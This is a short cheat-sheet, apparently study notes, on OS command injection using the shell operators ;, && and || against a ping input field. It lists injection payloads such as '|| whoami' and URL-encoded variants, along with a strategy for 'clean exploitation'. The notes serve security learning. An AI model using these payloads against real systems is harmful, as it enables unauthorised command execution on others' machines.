# ================================
# 1. AND Operator (&&)
# ================================

## Behavior:
Execute second command ONLY if first succeeds

## Example:
127.0.0.1 && whoami

## Execution:
ping -c 1 127.0.0.1 && whoami

## Result:
- ping success
- whoami executed

## Important:
If first command fails → second will NOT run


# ================================
# 2. OR Operator (||)
# ================================

## Behavior:
Execute second command ONLY if first fails

## Example:
127.0.0.1 || whoami

## Result:
- ping success → whoami NOT executed


# ================================
# 3. Exploitation Trick (OR)
# ================================

## Payload:
|| whoami

## Execution:
ping -c 1 || whoami

## Result:
- ping fails
- whoami executed

→ Clean command injection


# ================================
# 4. Comparison
# ================================

;   → always execute both commands
&&  → execute if first succeeds
||  → execute if first fails


# ================================
# 5. URL Encoding
# ================================

&& → %26%26
|| → %7c%7c

Example:
127.0.0.1%26%26whoami


# ================================
# 6. Usage Strategy
# ================================

- Use ; for basic testing
- Use && for controlled execution
- Use || for clean exploitation


# ================================
# 7. Key Takeaways
# ================================

- Operator behavior controls execution flow
- OR (||) is useful when original command breaks
- AND (&&) depends on success of first command
- Choosing correct operator is critical for exploitation
